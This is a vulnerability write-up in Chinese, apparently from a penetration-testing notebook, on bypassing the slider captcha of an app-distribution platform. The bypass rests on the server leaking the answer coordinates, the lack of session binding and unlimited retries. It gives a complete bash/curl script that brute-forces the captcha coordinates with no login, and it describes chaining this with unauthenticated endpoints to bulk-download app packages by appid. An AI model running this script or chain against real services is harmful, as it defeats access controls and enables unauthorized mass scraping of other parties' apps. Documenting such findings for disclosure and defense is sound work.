# 滑块验证码可自动化绕过（无会话绑定 + 服务端泄露坐标 + 无重试限制）

## 概述

App 内测分发平台的滑块验证码 `GET /clientapi/app/captcheck` 可被**无需 OCR、无需浏览器**的纯坐标暴破稳定通过：

- `ck`（题目 ID）与任何 Cookie/会话均无绑定，服务端不校验来源会话；
- 同一 `ck` 答错后不作废，可无限重试（命中后也仍可继续使用）；
- `captget` 的响应里直接给出滑块纵向正确位置 `ty`（以及 `tx`），攻击者只需一维扫描 `x`；
- 校验容差较大（实测 `x` 偏差约 ±5~9、`y` 偏差 ±5 均判通过）。

实测以 16 并发扫描 1504 个坐标点，**22.6 秒**即得到 `{"code":0,"data":true}`。

- 入口：`https://<host>/clientapi/app/{captget,captcheck}`
- 类型：captcha-bypass
- 等级：Low（单独不直接造成越权，但让验证码门形同虚设）

## 为什么值得记

该滑块是客户端下载流中的 Captcha 跳转门（前端 bundle 中渲染滑块组件，验证成功才回调 onSuccess 继续下载），且 `/admin/?appid=` 专属控制台 bundle 内同样包含该 `captcheck` 接口族。因此：

1. 任何批量/无人值守流程（批量取包、批量领取下载码、下载码/口令爆破、管理侧动作自动化）都能在 20 秒内过验证码，无人工、无打码成本；
2. 与同产品已确认的未授权接口（`getinfo` 任意 appid 枚举、`inhouse`/`plist`/`ipa` 全链无鉴权）叠加后，「按 appid 批量拖包」完全自动化；
3. 单 IP 可反复作答，未观察到失败次数限制或限速（1504 次连续请求全部正常返回）。

## 受影响的契约

- `GET /clientapi/app/captget?a=<appid>&k=<downloadKey>&lang=<lang>` → `{"code":0,"data":{"ck":"<32hex>","ib":"data:image/jpeg;base64,...","tb":"data:image/png;base64,...","tw":63,"th":63,"tx":<正确答案x>,"ty":<正确答案y>}}`，**响应头无 Set-Cookie**
- `GET /clientapi/app/captcheck?a=<appid>&k=<downloadKey>&lang=<lang>&cp=<x,y>&ck=<ck>` → 命中 `{"code":0,"message":"success","data":true}`；未命中 `{"code":501,"message":"验证失败，请重新验证"}`
- 前置条件：无登录、无 Cookie、无 Token；`k` 来自未授权的 `/clientapi/app/getinfo`（动态，现取现用）

## 复现（完整脚本）

```bash
BASE=${BASE:-https://<host>}     # 分发子域，别用主站
APPID=${APPID:-<appid>}

# 1) 未授权现取动态 downloadKey
K=$(curl -sk "$BASE/clientapi/app/getinfo?appid=$APPID" \
    | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["downloadKey"])')

# 2) 取题：拿到 ck 与服务端下发的正确 y（ty）
curl -sk "$BASE/clientapi/app/captget?a=$APPID&k=$K&lang=zh_CN" -o q.json
python3 -c 'import json;d=json.load(open("q.json"))["data"];print("ck=",d["ck"],"tx=",d["tx"],"ty=",d["ty"],"tw=",d["tw"],"th=",d["th"])'
CK=$(python3 -c 'import json;print(json.load(open("q.json"))["data"]["ck"])')
TY=$(python3 -c 'import json;print(json.load(open("q.json"))["data"]["ty"])')

# 3) 固定 y=ty，一维扫 x（容差内必中）
for x in $(seq 0 5 234); do
  r=$(curl -sk "$BASE/clientapi/app/captcheck?a=$APPID&k=$K&lang=zh_CN&cp=$x,$TY&ck=$CK")
  case "$r" in *'"code":0'*) echo "HIT $x,$TY => $r"; break;; esac
done
```

纵向未中时把 `TY` 换成 `$((TY-10))`..`$((TY+10))` 重扫，或直接对 `x=0..234 / y=0..155`（步长 5，1504 点，16 并发）全扫 —— 实测 22.6s 出结果。

## 判据与对照

- 命中：`{"code":0,"message":"success","data":true}`；未命中：`{"code":501,"message":"验证失败，请重新验证"}`（ck 不作废，继续扫即可）
- 固定码 `cp=0,0`、`cp=100,100` 均失败 → 证明必须命中真实坐标，服务端不做宽松放行
- 空 cp / 空 ck / 缺 k → `{"code":501,"message":"请求参数错误"}`
- `captget` 响应无 `Set-Cookie`，带不带 Cookie 结果一致 → 会话绑定不存在

## 常见失败原因

1. `k` 过期或跨题复用 —— 每次流程重新 `getinfo` 取新 `k`；
2. `ck` 与 `k` 不来自同一次 `captget` —— 必须成对；
3. `appid` 不存在 → 501「应用【X】不存在」，先确认 appid 有效（大小写不敏感）；
4. 拿 200 状态就当成功 —— 必须看 body 的 `code`。

## 与其他条目的关系

- `app-dist-spa-clientapi-getinfo-webclip-unauth-appid-enum`：本条的 `k` 由它的 `getinfo` 下发；
- `app-dist-spa-inhouse-plist-osskey-unauth-ipa-download-chain`：本条负责过掉下载链前的验证码门。